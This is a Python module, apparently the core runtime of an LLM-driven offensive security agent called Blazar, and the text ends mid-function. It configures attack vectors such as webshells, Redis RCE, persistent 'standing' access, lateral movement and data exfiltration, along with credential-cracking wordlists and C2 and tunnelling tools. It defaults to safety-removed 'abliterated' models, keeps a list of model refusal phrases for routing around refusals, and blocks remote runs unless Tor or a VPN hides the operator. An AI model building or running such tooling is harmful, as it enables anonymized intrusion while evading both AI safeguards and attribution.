"""Blazar core runtime (compartmentalized implementation).

Imported by facade modules and the ``agent_common`` shim.

The original harness relied on a shell string plus regexes.  This module keeps
the human confirmation boundary, but parses commands into argv lists before
execution.  The unattended path is intentionally more restrictive than the
interactive path.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import html
import json
import os
import re
import shlex
import shutil
import subprocess
import textwrap
import time
from dataclasses import dataclass, asdict, field
from pathlib import Path
from typing import Any, Callable, Iterable, Mapping, Sequence
from urllib.error import HTTPError, URLError
from urllib.parse import parse_qs, quote_plus, urlencode, urlparse, urlunparse
from urllib.request import HTTPCookieProcessor, Request, build_opener

# Package lives in blazar_core/; product paths stay at repo root.
BASE_DIR = Path(__file__).resolve().parent.parent
MASTER_PROMPT_PATH = BASE_DIR / "master_prompt.md"
PLAYBOOKS_DIR = BASE_DIR / "playbooks"
SKILLS_DIR = BASE_DIR / "skills"
DEFAULT_PLAYBOOK_PATH = PLAYBOOKS_DIR / "web_recon.json"
TOOL_CATALOG_PATH = BASE_DIR / "tool_catalog.json"
TOOL_RECIPES_PATH = BASE_DIR / "tool_recipes.json"
REPORTS_DIR = BASE_DIR / "reports"
MEMORY_PATH = BASE_DIR / "memory.jsonl"
ROUTE_STATUSES = frozenset({"open", "proven", "attempted", "closed"})
ROUTE_VECTORS = frozenset(
    {
        "basic_auth",
        "form_auth",
        "path_nuclei",
        "sqli",
        "xss",
        "csrf",
        "ssrf",
        "lfi",
        "xxe",
        "graphql_probe",
        "content_discovery",
        "auth_catchall",
        "ssh_auth",
        "ftp_anon",
        "redis_info",
        "redis_dump",
        "redis_rce",
        "php2shell",
        "version_lookup",
        "version_exploit",
        "exploit_signal",
        "admin_access",
        "cmdi",
        "upload",
        "webshell",
        "rce",
        "standing",
        "zap_baseline",
        "zap_full",
        "wpscan",
        "lateral_scan",
        "lan_discovery",
        "lateral_ssh",
        "idor",
        "jwt",
        "jwt_ato",
        "blind_sqli",
        "graphql_exfil",
        "graphql_batch",
        "graphql_ssrf",
        "graphql_idor",
        "ssti",
        "mass_assign",
        "bypass403",
        "source_leak",
        "waf_evasion",
        "race",
        "cloud_bucket",
        "imds_ssrf",
        "deserialization",
        "smuggling",
        "cache",
    }
)

# N6 Stage-2 stuck-loop soft policy: same endpoint×N with no new tags → skip.
# Still CONFIRM ALL — never YOLO auto-mutate outside gated recipes.
STUCK_LOOP_MAX_ATTEMPTS = 3
# Meta / bookkeeping tags must not reset or clear the stuck gate.
_STUCK_LOOP_META_TAGS = frozenset(
    {
        "stuck_loop_skip",
        "attack_done",
        "attack_class_miss",
        "idor_tested",
        "jwt_tested",
        "sqli_attack_done",
        "xss_attack_done",
        "cmdi_attack_done",
        "upload_attack_done",
        "login_attack_done",
    }
)

# Conservative common TCP set (web + auth/DB/cache listeners). Bare recon keeps this;
# deep recon + campaign host/IP may use --top-ports 1000 (R2/N30) unless BLAZAR_NMAP_PORTS.
_COMMON_TCP_PORTS = "21,22,80,443,3306,3389,6379,8080,8443"
_COMMON_TCP_PORT_LIST = tuple(p.strip() for p in _COMMON_TCP_PORTS.split(",") if p.strip())
_HYDRA_PASS_LINE_CAP = 100_000  # N72: shared hydra/JWT/hashcat cap (was 10k)
_CAMPAIGN_TOP_PORTS = 1000
# N30: consecutive Stage-2 rewrite→same-key before skip / fail-closed.
REWRITE_CIRCUIT_BREAKER_N = 3
# N30 budget clamps (same as adaptive walk / --steps).
_BUDGET_MIN = 4
_BUDGET_MAX = 20
# N30 cheap-attack pad binaries (deferred until Access miss / deep profile).
_CHEAP_ATTACK_PAD_BINARIES = frozenset(
    {
        "nuclei",
        "wpscan",
        "zap",
        "zap-cli",
        "zap.sh",
        "zaproxy",
        "nikto",
        "searchsploit",
        "whatweb",
        "nmap",
        "sslscan",
        "testssl.sh",
        "gobuster",
        "feroxbuster",
        "ffuf",
        "masscan",
    }
)
_CHEAP_ATTACK_ACCESS_BINARIES = frozenset(
    {
        "blazar-attack",
        "blazar-probe",
        "blazar-surface",
        "hydra",
        "curl",
        "redis-cli",
    }
)
# Hosts that ACK everything (CDN/honeypot/firewall) poison Stage 2 — summarize & distrust.
_OPEN_PORT_NOISE_THRESHOLD = 40
_HIGH_VALUE_SERVICE_PORTS = frozenset(
    {"21", "22", "80", "81", "443", "3306", "3389", "6379", "8080", "8443", "8000", "8888"}
)

# Gated binaries whose presence we cache via shutil.which / PATH lookup.
_GATED_BINARY_NAMES = (
    "nuclei",
    "gobuster",
    "feroxbuster",
    "testssl.sh",
    "sslscan",
    "hydra",
    "nikto",
    "sqlmap",
    "searchsploit",
    "redis-cli",
    "mysqldump",
    "mysql",
    "blazar-probe",
    "blazar-attack",
    "blazar-egress",
    "zaproxy",
    "zap.sh",
    "zap-baseline.py",
    "wpscan",
    "hashcat",
    "john",
    "sliver-client",
    "sliver-server",
    "msfconsole",
    # N29 Parrot extra-tools (gated / PATH cache)
    "subfinder",
    "amass",
    "httpx",
    "masscan",
    "shodan",
    "ffuf",
    "dalfox",
    "arjun",
    "netexec",
    "crackmapexec",
    "chisel",
    "ligolo-proxy",
    "ligolo-agent",
    "ligolo-ng",
    "bloodhound",
    "bloodhound-python",
    # N42 historical URL + ASN/CIDR (CONFIRM only)
    "gau",
    "waybackurls",
    "waymore",
    "metabigor",
    # N43 Censys twin (CONFIRM; opt-in API — curl fallback also used)
    "censys",
)
_TOOL_AVAIL_CACHE: dict[str, bool] = {}
_TOOL_RECIPES_CACHE: dict[str, Any] | None = None
_TOOL_CATALOG_CACHE: list[dict[str, Any]] | None = None
_HYDRA_MODULES = frozenset(
    {
        "ssh",
        "ftp",
        "ftps",
        "telnet",
        "http-get",
        "http-post-form",
        "http-get-form",
        "https-get",
        "https-post-form",
        "https-get-form",
        "http-head",
        "https-head",
        "smb",
        "rdp",
        "mysql",
        "postgres",
        "vnc",
        "snmp",
        "ldap",
        "imap",
        "pop3",
        "smtp",
    }
)
# Stage 2 defaults: tiny lists so gated walk reaches the assessment card.
# Override with HYDRA_USER_WORDLIST / HYDRA_PASS_WORDLIST (capped at 100k lines).
# Full rockyou is never a silent default (R2).
_HYDRA_USER_CANDIDATES = (
    "/usr/share/wordlists/metasploit/http_default_users.txt",
    "/usr/share/wordlists/metasploit/unix_users.txt",
)
_HYDRA_PASS_CANDIDATES = (
    "/usr/share/wordlists/metasploit/http_default_pass.txt",
    "/usr/share/wordlists/seclists/Passwords/Common-Credentials/darkweb2017_top-100.txt",
    "/usr/share/wordlists/seclists/Passwords/Common-Credentials/best110.txt",
    "/usr/share/wordlists/fasttrack.txt",
    "/usr/share/wordlists/metasploit/unix_passwords.txt",
)
_HYDRA_WAIT_SECS = 8
_DEFAULT_CMD_TIMEOUT = 120
# Once recon tags http_unreachable (TCP open, HTTP hung/0-byte), keep HTTP-tool
# budgets short so Stage 2 does not burn ~120s per blazar-attack module.
_HTTP_UNREACHABLE_CMD_TIMEOUT = 20
_HYDRA_CMD_TIMEOUT = 60
_SQLMAP_CMD_TIMEOUT = 300
_SQLMAP_INJECTION_PARAM_RE = re.compile(
    r"(?i)[?&](?:"
    r"id|cat|category|page|uid|user_id|item|pid|product|article|post|news|"
    r"sid|qid|order|sort|filter|search_id|tid|cid|select|column|table|query"
    r")="
)
_SQLMAP_REDIRECTISH_PARAM_RE = re.compile(
    r"(?i)[?&](?:"
    r"redirect_to|redirect|next|return|returnurl|return_url|continue|"
    r"dest|destination|url|goto|redir|target|ref|referer|referrer"
    r")="
)
_ZAP_CMD_TIMEOUT = 600
_STRUCTURAL_FINDING_TAGS = frozenset(
    {
        "open_ports",
        "ports",
        "tls_ports",
        "tls_review",
        "dns",
        "whois",
        "directory_listing",
        "index_of",
        "content_paths",
        "nikto_hits",
        "nuclei_hits",
        "nuclei_fingerprint",
        "nuclei_empty",
        "http_alt_ports",
        "http_alt_fingerprint",
        "http_alt_needs_https",
        "tls_alt_ports",
        "login_candidate",
        "login_form",
        "basic_auth",
        "auth_required",
        "auth_catchall",
        # access_proof / exploit_signal intentionally NOT structural —
        # multiple Stage 2 proofs (hydra + XSS + CSRF) must append, not overwrite.
        "sqli",
        "app_class",
        "path_404",
    }
)

# VPN / anonymizing interface name prefixes (Parrot / common Linux).
_ANON_IFACE_PREFIXES = ("tun", "wg", "nordlynx", "ppp", "tap")
_DEFAULT_DIR_WORDLIST = "/usr/share/wordlists/dirb/common.txt"
# Paths usually uninteresting for follow-up probes (still kept in raw findings).
_JUNK_CONTENT_PATHS = frozenset(
    {
        "/",
        "/favicon.ico",
        "/robots.txt",
        "/sitemap.xml",
        "/sitemap.xml.gz",
        "/.well-known",
        "/.well-known/",
        "/cgi-bin",
        "/cgi-bin/",
        "/icons",
        "/icons/",
        "/images",
        "/images/",
        "/img",
        "/img/",
        "/css",
        "/css/",
        "/js",
        "/js/",
        "/static",
        "/static/",
        "/assets",
        "/assets/",
        "/fonts",
        "/fonts/",
        "/media",
        "/media/",
        "/docs",
        "/docs/",
        "/manual",
        "/manual/",
        "/server-status",
        "/server-info",
        # Closing-tag false paths from http_body slash-mine (</title>→/title).
        "/a",
        "/body",
        "/head",
        "/html",
        "/title",
        "/script",
        "/style",
        "/h1",
        "/h2",
        "/h3",
        "/h4",
        "/h5",
        "/h6",
        "/div",
        "/span",
        "/meta",
        "/link",
        "/form",
        "/input",
        "/button",
        "/table",
        "/tr",
        "/td",
        "/ul",
        "/ol",
        "/li",
        "/nav",
        "/header",
        "/footer",
        "/main",
        "/section",
        "/article",
        "/iframe",
        "/svg",
        "/noscript",
        "/record",  # dirb common.txt ghost + soft-404 noise
    }
)
_JUNK_PATH_EXTENSIONS = frozenset(
    {
        ".css",
        ".js",
        ".map",
        ".png",
        ".jpg",
        ".jpeg",
        ".gif",
        ".ico",
        ".svg",
        ".webp",
        ".woff",
        ".woff2",
        ".ttf",
        ".eot",
        ".mp4",
        ".mp3",
        ".avi",
        ".pdf",
    }
)
_INTERESTING_PATH_MARKERS = (
    "edit",
    "admin",
    "login",
    "signin",
    "sign-in",
    "auth",
    "upload",
    "backup",
    "bak",
    "old",
    "config",
    "console",
    "dashboard",
    "manager",
    "phpmyadmin",
    "wp-admin",
    "wp-login",
    "api",
    "debug",
    "test",
    "shell",
    "cmd",
    ".git",
    ".env",
    "secret",
    "passwd",
    "password",
    "reset",
    "register",
    "signup",
    "panel",
    "portal",
    "dump",
    "sql",
    "wp-content",
    "cgi-bin",
)
# Higher-priority triage families (score boosts applied in _path_interest_score).
_PATH_TRIAGE_BOOSTS: tuple[tuple[str, int, str], ...] = (
    (r"(?i)/edit", 45, "edit"),
    (r"(?i)(?:^|/)(?:admin|administrator|wp-admin)(?:/|$)", 42, "admin"),
    (r"(?i)(?:login|signin|sign-in|wp-login|auth)", 40, "login"),
    (r"(?i)(?:upload|fileupload|uploader)", 38, "upload"),
    (r"(?i)(?:\.git(?:/|$)|\.svn(?:/|$)|\.hg(?:/|$))", 50, "vcs"),
    (r"(?i)(?:backup|bak|old|dump|\.sql(?:\.gz)?$|\.tar(?:\.gz)?$|\.zip$)", 40, "backup"),
    (r"(?i)(?:\.env(?:\.|$)|\.htaccess|web\.config|phpinfo)", 48, "secrets"),
    # F4: deepen login / GraphQL / config / lab module paths.
    (r"(?i)(?:^|/)(?:config|configuration)(?:\.php|/|$)", 46, "config"),
    (r"(?i)(?:graphql|graphiql|playground)", 44, "graphql"),
    (r"(?i)(?:vulnerabilit|/sqli|/xss|/csrf)", 43, "lab_module"),
    (r"(?i)(?:^|/)(?:console|debugger|werkzeug)(?:/|$)", 55, "debug_console"),
)
_LOGIN_PATH_MARKERS = (
    "login",
    "signin",
    "sign-in",
    "sign_in",
    "wp-login",
    "auth",
    "session",
    "account/login",
    "user/login",
)
_HTTP_ALT_PORTS = frozenset({"8080", "8000", "8888", "8008", "81"})
_TLS_ALT_PORTS = frozenset({"8443", "81"})

# Policy rails — patterns + waive predicates live in policy_rails (single source).
from blazar_core.policy_rails import (  # noqa: E402
    ALWAYS_BLOCK_PATTERNS,
    AUTONOMOUS_ALLOW_BINARIES,
    EXPLOIT_TOOL_PATTERNS,
    STAGE2_AUTO_GATED_BINARIES,
    confirm_waive_applies,
    is_always_blocked,
    is_exploit_tool,
    is_shallow_stage1_content_discovery,
    is_stage2_auto_gated,
)

_READ_ONLY_LOOKUP_TOOLS = {
    "hydra",
    "sqlmap",
    "msfconsole",
    "sliver-client",
    "sliver-server",
    "nikto",
    "gobuster",
    "feroxbuster",
    "nuclei",
    "john",
    "hashcat",
    "enum4linux-ng",
    "netexec",
    "snmpwalk",
    "ettercap",
    "responder",
}
_TARGET_TOOLS = {
    "nmap",
    "arp-scan",
    "whatweb",
    "dig",
    "host",
    "whois",
    "curl",
    "blazar-headers",
    "blazar-surface",
}
_LOCAL_ONLY_BINARIES = frozenset({"ss", "lsof", "netstat"})
_LOOPBACK_HOSTS = frozenset({"localhost", "127.0.0.1", "::1"})
OPERATOR_MODES = frozenset({"normal", "recon_only", "wait_before_exploit"})
# Recon Beta: Stage-1 playbooks only (exploit/vuln gated playbooks removed).
PLAYBOOK_IDS = ("web_recon", "network_recon", "infra_checks")
_IPV4_RE = re.compile(r"^(?:\d{1,3}\.){3}\d{1,3}$")
_IPV6_RE = re.compile(r"^\[?[0-9a-fA-F:]+\]?$")
_SHELL_PUNCTUATION = {";", "&&", "||", "&", ">", ">>", "<", "<<", "`"}
_TARGET_RE = re.compile(
    r"(?<![\w.-])(?:localhost|127\.0\.0\.1|::1|"
    r"(?:\d{1,3}\.){3}\d{1,3}|[a-zA-Z0-9][a-zA-Z0-9.-]+\.[a-zA-Z]{2,})(?![\w.-])"
)
# Last-label denylist: filenames and tool binaries that look like host.tld.
# Real rare TLDs (e.g. .sh) are sacrificed so testssl.sh / rockyou.txt never
# become false-positive out_of_scope targets.
_FILE_LIKE_EXTENSIONS = frozenset(
    {
        "txt",
        "json",
        "ccn",
        "lst",
        "wordlist",
        "wordlists",
        "dict",
        "dic",
        "sh",
        "bash",
        "zsh",
        "py",
        "pl",
        "rb",
        "php",
        "js",
        "ts",
        "jsx",
        "tsx",
        "css",
        "html",
        "htm",
        "xml",
        "yml",
        "yaml",
        "toml",
        "ini",
        "cfg",
        "conf",
        "config",
        "csv",
        "log",
        "md",
        "rst",
        "bak",
        "old",
        "tmp",
        "temp",
        "swp",
        "pem",
        "crt",
        "cer",
        "key",
        "p12",
        "pfx",
        "pcap",
        "cap",
        "pcapng",
        "gz",
        "tgz",
        "zip",
        "tar",
        "bz2",
        "xz",
        "7z",
        "rar",
        "bin",
        "exe",
        "dll",
        "so",
        "dylib",
        "deb",
        "rpm",
        "iso",
        "img",
        "db",
        "sqlite",
        "sql",
        "jar",
        "war",
        "ear",
        "class",
        "o",
        "a",
        "lib",
        "nmap",
        "gnmap",
        "nessus",
        "burp",
        "xml",
        "out",
        "err",
        "pid",
        "lock",
        "sum",
        "mod",
        "go",
        "rs",
        "c",
        "h",
        "cpp",
        "hpp",
        "java",
        "lua",
        "asp",
        "aspx",
        "jsp",
        "wadl",
        "wsdl",
        "har",
        "cookie",
        "cookies",
        "session",
        "jwt",
        # Code / prose false hosts (model ask_scope invents dotted identifiers)
        "acknowledge",
        "confirm",
        "execute",
        "import",
        "return",
        "function",
        "method",
        "module",
    }
)
# Allowlist for multi-char gTLDs when rejecting code-like dotted identifiers.
_COMMON_GTLDS = frozenset(
    {
        "com",
        "net",
        "org",
        "io",
        "dev",
        "app",
        "cloud",
        "edu",
        "gov",
        "mil",
        "info",
        "biz",
        "name",
        "pro",
        "xyz",
        "online",
        "site",
        "tech",
        "store",
        "shop",
        "blog",
        "me",
        "co",
        "uk",
        "us",
        "eu",
        "de",
        "fr",
        "nl",
        "be",
        "ch",
        "at",
        "it",
        "es",
        "ca",
        "au",
        "nz",
        "jp",
        "kr",
        "cn",
        "in",
        "br",
        "ru",
        "tv",
        "cc",
        "gg",
        "ai",
        "gg",
        "local",
        "internal",
        "lan",
        "test",
        "example",
        "invalid",
        "localhost",
    }
)
_URL_SCHEME_RE = re.compile(
    r"(?:https?|ssh|ftp|ftps|rdp|mysql|postgres|postgresql|redis|smb|ldap)://[^\s\"']+",
    re.IGNORECASE,
)
_SECRET_RE = re.compile(
    r"(?i)(?:"
    r"(?:api[_-]?key|token|secret|password|passwd)\s*[:=]\s*\S+"
    r"|(?:authorization)\s*:\s*bearer\s+\S+"
    r"|(?:authorization)\s*[:=]\s*\S+"
    r"|(?:cookie|set-cookie)\s*:\s*[^\n\r]+"
    r"|(?:BLAZAR_HTTP_(?:COOKIE|BASIC|COOKIE_B|BASIC_B|COOKIE_C|BASIC_C)|BLAZAR_AUTH_[BC]|BLAZAR_AUTH_ROLE_[ABC]|SESSION_COOKIE|BLAZAR_JWT)\s*=\s*\S+"
    r"|(?:xss_session_captured|captured_cookies|XSS session auto-capture cookies)\s*[:=]\s*\S+"
    r"|(?:forged_jwt|cracked_jwt|access_token)\s*[:=]\s*\S+"
    r"|\beyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*\b"
    # N12 IMDS / IAM / bucket secrets
    r"|(?:AccessKeyId|SecretAccessKey|SessionToken)\s*[=:]\s*\S+"
    r"|(?:aws_access_key_id|aws_secret_access_key|aws_session_token)\s*[=:]\s*\S+"
    r"|\"(?:AccessKeyId|SecretAccessKey|Token|access_token)\"\s*:\s*\"[^\"]+\""
    r"|(?:imds_AccessKeyId|imds_SecretAccessKey|imds_Token|imds_access_token)\s*[=:]\s*\S+"
    # N13 deser / cache deception secrets
    r"|(?:cache_deception_secret|DB_PASSWORD|deser_secret)\s*[=:]\s*\S+"
    r")"
)
_ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")
# Longer states first so open|filtered is not partially matched as "open".
_NMAP_PORT_LINE_RE = re.compile(
    r"^(\d+)/(tcp|udp)\s+(open\|filtered|filtered\|open|open|closed|filtered)\s+(\S+)",
    re.MULTILINE | re.IGNORECASE,
)
_EVIDENCE_ONLY_FINDING_TAGS = frozenset(
    {
        "open_ports",
        "tls_ports",
        "ports",
        "http_alt_ports",
        "tls_alt_ports",
        "dns",
        "dns_a",
        "dns_records",
        "http_headers",
        "security_headers",
    }
)
# Proof-of-impact tags belong to SUCCESS parsers only — never playbook satisfies placeholders.
# Attempt tags (*_attack_done / *_tested) may still be stamped by mark_playbook_progress.
_PROOF_ONLY_FINDING_TAGS = frozenset(
    {
        "sqli_dumped",
        "cmdi_rce",
        "webshell_rce",
        "webshell_path",
        "xss_exploited",
        "csrf_exploited",
        "admin_access_proven",
        "auth_proven",
        "auth_access_proof",
        "rce_proof",
        "access_proof",
        "data_exfil",
        "mysql_dump",
        "redis_unauth",
        "standing_shell_fired",
        "standing_access_proven",
    }
)
DEFAULT_OLLAMA_MODEL = "huihui_ai/qwen3.5-abliterated:9b"
# Abliterated / cyber cascade: larger Qwen primary (8GB VRAM), then WRN cyber,
# foundation-sec, dolphin3 last-resort. gpt-oss:20b is opt-in via BLAZAR_MODEL
# (smoked 2026-09-26; keep off default cascade — MoE is heavy on 8GB).
DEFAULT_OLLAMA_FALLBACKS = (
    "WhiteRabbitNeo/Llama-3.1-WhiteRabbitNeo-2-8B",
    "huihui_ai/foundation-sec-abliterated",
    "dolphin3:8b",
)
_MODEL_REFUSAL_MARKERS = (
    "i can't assist",
    "i cannot assist",
    "i can't help",
    "i cannot help",
    "i'm not able to help",
    "i am not able to help",
    "as an ai language model",
    "against my ethical",
    "i must refuse",
    "i have to refuse",
    "cannot provide assistance",
    "won't help with hacking",
    "will not help with hacking",
    "illegal and unethical",
    "i won't assist with",
    "i will not assist with",
    "i'm sorry, but i can't help with that",
    "i am sorry, but i can't help with that",
    "not able to assist with hacking",
    "cannot help with unauthorized",
    "i can't help with hacking",
    "i cannot help with hacking",
    "against my programming",
    "as a responsible ai",
)
_WHATWEB_TITLE_RE = re.compile(r"Title\[([^\]]+)\]", re.IGNORECASE)
_WHATWEB_SERVER_RE = re.compile(r"HTTPServer\[([^\]]+)\]", re.IGNORECASE)
_WHATWEB_IP_RE = re.compile(r"IP\[([^\]]+)\]", re.IGNORECASE)
_WHATWEB_COOKIES_RE = re.compile(r"Cookies\[([^\]]+)\]", re.IGNORECASE)
_WHATWEB_AUTH_RE = re.compile(
    r"WWW-Authenticate\[([^\]]*)\](?:\[([^\]]*)\])?",
    re.IGNORECASE,
)

# Ollama's structured-output mode constrains generation to the action protocol.
# Parsing and execution policy remain independently enforced after generation.
# N54: rationale ≤120 chars; deep attack profile requires rationale on action=run.
RATIONALE_MAX_CHARS = 120

_ACTION_JSON_PROPERTIES: dict[str, Any] = {
    "action": {"type": "string", "enum": ["run", "report", "ask_scope"]},
    "command": {"type": "string", "maxLength": 300},
    "objective": {"type": "string"},
    "rationale": {"type": "string", "maxLength": RATIONALE_MAX_CHARS},
    "summary": {"type": "string"},
    "report": {"type": "string"},
    "evidence_refs": {"type": "array", "items": {"type": "string"}},
    "confidence": {"type": "number", "minimum": 0, "maximum": 1},
    "question": {"type": "string"},
}

# Cheap / non-deep: action only required at schema level (extract still tolerant).
ACTION_JSON_SCHEMA_BASE: dict[str, Any] = {
    "type": "object",
    "properties": dict(_ACTION_JSON_PROPERTIES),
    "required": ["action"],
    "additionalProperties": False,
}

# Deep (N35 default): run must include command + rationale citing evidence.
ACTION_JSON_SCHEMA: dict[str, Any] = {
    "type": "object",
    "properties": dict(_ACTION_JSON_PROPERTIES),
    "required": ["action"],
    "additionalProperties": False,
    "allOf": [
        {
            "if": {
                "properties": {"action": {"const": "run"}},
                "required": ["action"],
            },
            "then": {"required": ["command", "rationale"]},
        },
        {
            "if": {
                "properties": {"action": {"const": "report"}},
                "required": ["action"],
            },
            "then": {"required": ["summary"]},
        },
        {
            "if": {
                "properties": {"action": {"const": "ask_scope"}},
                "required": ["action"],
            },
            "then": {"required": ["question"]},
        },
    ],
}


def action_json_schema(*, deep: bool = True) -> dict[str, Any]:
    """Return ACTION JSON schema; deep requires rationale on ``run`` (N54)."""
    return ACTION_JSON_SCHEMA if deep else ACTION_JSON_SCHEMA_BASE


def require_run_rationale_for_profile(
    attack_profile: str | None = None,
    *,
    state: "SessionState | None" = None,
    environ: Mapping[str, str] | None = None,
) -> bool:
    """True when deep attack profile should require run.rationale (N54)."""
    if attack_profile is not None:
        return str(attack_profile).strip().lower() == "deep"
    try:
        return resolve_attack_profile(state=state, environ=environ) == "deep"
    except Exception:  # noqa: BLE001 — fail-open to deep default
        return True


def note_schema_fail(
    state: "SessionState | None",
    reason: str = "",
) -> int:
    """Increment session schema-fail counter (N54 HUD mishaps / n30)."""
    if state is None:
        return 0
    count = int(getattr(state, "schema_fail_count", 0) or 0) + 1
    state.schema_fail_count = count
    state.last_schema_fail_reason = (reason or "invalid ACTION JSON")[:160]
    return count


def note_schema_retry_ok(state: "SessionState | None") -> int:
    """Increment successful same-model schema-retry recoveries (N54)."""
    if state is None:
        return 0
    count = int(getattr(state, "schema_retry_count", 0) or 0) + 1
    state.schema_retry_count = count
    return count


def n30_hud_counters(session: "SessionState | None" = None) -> dict[str, Any]:
    """HUD ``n30`` — schema-fail / retry counters (N54 strengthens N30 micro-retry)."""
    if session is None:
        return {
            "schema_fails": 0,
            "schema_retries": 0,
            "last_schema_fail": "",
            "attack_profile": "deep",
        }
    return {
        "schema_fails": int(getattr(session, "schema_fail_count", 0) or 0),
        "schema_retries": int(getattr(session, "schema_retry_count", 0) or 0),
        "last_schema_fail": str(
            getattr(session, "last_schema_fail_reason", "") or ""
        )[:120],
        "attack_profile": str(
            getattr(session, "attack_profile", "") or "deep"
        ).strip().lower()
        or "deep",
    }


from blazar_core.policy_gate import (  # noqa: E402
    PolicyDecision,
    _parse_pipeline,
    _stage_binaries,
    _command_targets,
    _is_path_like_token,
    _is_plausible_host_token,
    extract_named_targets,
    is_scope_approval_answer,
    is_gated_confirm_answer,
    is_confirm_all_answer,
    ask_scope_names_host,
    _is_help_only_lookup,
    _operator_listener_hosts,
    _scope_allows,
    _nmap_uses_syn_scan,
    _nmap_has_url_target,
    is_allowed_anonsurf_sudo,
    _filter_operator_listen_targets,
    policy_decision,
)

@dataclass
class ExecutionResult:
    command: str
    decision: PolicyDecision
    returncode: int
    stdout: str
    stderr: str
    timed_out: bool = False

    @property
    def combined_output(self) -> str:
        return (self.stdout + ("\n" if self.stdout and self.stderr else "") + self.stderr).strip()

    def to_dict(self) -> dict[str, Any]:
        data = asdict(self)
        data["decision"] = asdict(self.decision)
        data["combined_output"] = redact_secrets(self.combined_output)
        return data


@dataclass(frozen=True)
class AgentAction:
    kind: str
    command: str = ""
    rationale: str = ""
    objective: str = ""
    report: str = ""
    evidence_refs: tuple[str, ...] = ()
    confidence: float | None = None
    raw: str = ""


@dataclass(frozen=True)
class AnonRoutingStatus:
    """Best-effort anonymity routing check for live remote assessments."""

    ok: bool
    required: bool
    mode: str  # off | warn | block
    signals: tuple[str, ...]
    message: str

    @property
    def should_block(self) -> bool:
        return bool(self.required and not self.ok and self.mode == "block")


from blazar_core.session_state import (  # noqa: E402
    LoopControl,
    SessionState,
    _parse_last_reported_state,
    _seal_http_auth_blob,
    _seal_session_http_auth,
    _session_secret_bytes,
    _unseal_http_auth_blob,
    _unseal_session_http_auth,
)

def command_binary(command: str) -> str:
    text = (command or "").strip()
    if not text:
        return ""
    return Path(text.split()[0]).name.lower()


def is_loopback_host(host: str) -> bool:
    value = (host or "").strip().lower().strip("[]")
    if value in _LOOPBACK_HOSTS:
        return True
    if value.startswith("127."):
        return True
    return False


def has_remote_approved_target(approved: Iterable[str]) -> bool:
    """True when scope includes a non-loopback host/URL (remote web/network recon)."""
    for item in approved:
        text = str(item).strip()
        if not text:
            continue
        host = urlparse(text).hostname if "://" in text else text
        host = (host or text).strip().strip("[]")
        if host and not is_loopback_host(host):
            return True
    return False


def require_anon_env_enabled(environ: Mapping[str, str] | None = None) -> bool:
    """REQUIRE_ANON default on; set 0/false/off to disable."""
    env = environ if environ is not None else os.environ
    raw = str(env.get("REQUIRE_ANON", "1")).strip().lower()
    if raw in {"0", "false", "no", "off"}:
        return False
    if raw in {"1", "true", "yes", "on"}:
        return True
    return True


def anon_mode_from_env(
    approved_targets: Iterable[str],
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """ANON_MODE=warn|block. Default block for remote, off when not required."""
    env = environ if environ is not None else os.environ
    if not require_anon_env_enabled(env):
        return "off"
    if not has_remote_approved_target(approved_targets):
        return "off"
    raw = str(env.get("ANON_MODE", "block")).strip().lower()
    if raw in {"warn", "warning"}:
        return "warn"
    if raw in {"block", "refuse", "deny"}:
        return "block"
    return "block"


def _proxy_env_signals(environ: Mapping[str, str]) -> list[str]:
    signals: list[str] = []
    for key in ("ALL_PROXY", "all_proxy", "HTTPS_PROXY", "https_proxy", "HTTP_PROXY", "http_proxy"):
        value = str(environ.get(key, "")).strip()
        if not value:
            continue
        lowered = value.lower()
        if lowered.startswith(
            ("socks5://", "socks5h://", "socks4://", "socks://", "http://", "https://")
        ):
            signals.append(f"{key}={value}")
        elif "socks" in lowered or "9050" in lowered or "9150" in lowered or "1080" in lowered:
            signals.append(f"{key}={value}")
    return signals


def _anonsurf_status_output(
    runner: Callable[[], str] | None = None,
) -> str:
    """Run `anonsurf status` when available; injectable for tests."""
    if runner is not None:
        try:
            return runner() or ""
        except Exception:
            return ""
    if not shutil.which("anonsurf"):
        return ""
    try:
        completed = subprocess.run(
            ["anonsurf", "status"],
            capture_output=True,
            text=True,
            timeout=3,
            check=False,
        )
        return ((completed.stdout or "") + "\n" + (completed.stderr or "")).strip()
    except (OSError, subprocess.TimeoutExpired):
        return ""


def _anonsurf_signals(output: str) -> list[str]:
    text = (output or "").strip()
    if not text:
        return []
    lowered = text.lower()
    positive = (
        "enabled",
        "active",
        "running",
        "started",
        "tor is",
        "anonsurf is on",
        "status: on",
        "connected",
    )
    negative = ("disabled", "stopped", "inactive", "not running", "status: off")
    if any(marker in lowered for marker in negative) and not any(
        marker in lowered for marker in ("enabled", "running", "active", "started")
    ):
        return []
    if any(marker in lowered for marker in positive) or "tor" in lowered:
        return ["anonsurf:" + " ".join(text.split())[:120]]
    return []


def _vpn_iface_signals(ifaces: Sequence[str] | None = None) -> list[str]:
    """Detect common VPN tunnel interface names (best-effort, offline)."""
    names: list[str]
    if ifaces is not None:
        names = [str(n).strip() for n in ifaces if str(n).strip()]
    else:
        names = []
        try:
            sys_class = Path("/sys/class/net")
            if sys_class.is_dir():
                names = [p.name for p in sys_class.iterdir() if p.name]
        except OSError:
            names = []
    signals: list[str] = []
    for name in names:
        lowered = name.lower()
        if any(lowered == prefix or lowered.startswith(prefix) for prefix in _ANON_IFACE_PREFIXES):
            if lowered in {"lo", "docker0"}:
                continue
            signals.append(f"iface:{name}")
    return signals


def detect_anon_signals(
    *,
    environ: Mapping[str, str] | None = None,
    anonsurf_runner: Callable[[], str] | None = None,
    anonsurf_output: str | None = None,
    vpn_ifaces: Sequence[str] | None = None,
    check_anonsurf: bool = True,
    check_vpn_ifaces: bool = True,
) -> list[str]:
    """Collect best-effort anonymity signals (proxies / anonsurf / VPN ifaces).

    Designed for Parrot OS; injectable for self-tests without real Tor.
    """
    env = environ if environ is not None else os.environ
    signals: list[str] = []
    signals.extend(_proxy_env_signals(env))
    if check_anonsurf:
        output = (
            anonsurf_output
            if anonsurf_output is not None
            else _anonsurf_status_output(anonsurf_runner)
        )
        signals.extend(_anonsurf_signals(output))
    if check_vpn_ifaces:
        signals.extend(_vpn_iface_signals(vpn_ifaces))
    seen: set[str] = set()
    out: list[str] = []
    for item in signals:
        if item in seen:
            continue
        seen.add(item)
        out.append(item)
    return out


def evaluate_anon_guard(
    approved_targets: Iterable[str],
    *,
